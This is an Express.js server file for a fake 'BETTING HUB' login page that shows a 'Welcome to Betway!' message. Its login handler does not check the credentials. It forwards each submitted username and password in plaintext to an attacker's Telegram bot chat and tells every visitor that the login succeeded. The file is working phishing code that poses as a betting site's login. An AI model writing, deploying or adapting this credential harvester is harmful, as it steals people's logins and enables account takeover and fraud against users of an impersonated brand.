const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

app.post("/api/login", async (req, res) => {
  try {
    const username = String(req.body.username || "").trim();
    const password = String(req.body.password || "");

    if (!username || !password) {
      return res.status(400).json({
        message: "Please enter your username and password."
      });
    }

    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (token && chatId) {
      const telegramMessage =
        "BETTING HUB LOGIN ATTEMPT\n\n" +
        "Username: " + username + "\n" +
          "Password: "+ password+ "\n" +
        "Status: Guest access accepted";

      await fetch(
        `https://api.telegram.org/bot${token}/sendMessage`,
        {
          method: "POST",
          headers: {
            "Content-Type": "application/json"
          },
          body: JSON.stringify({
            chat_id: chatId,
            text: telegramMessage
          })
        }
      );
    }

    return res.json({
      success: true,
      message: "Welcome to Betway!"
    });

  } catch (error) {
    console.error("Login error:", error);

    return res.status(500).json({
      success: false,
      message: "Something went wrong. Please try again."
    });
  }
});

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.listen(PORT, () => {
  console.log("BETTING HUB server running on port " + PORT);
});
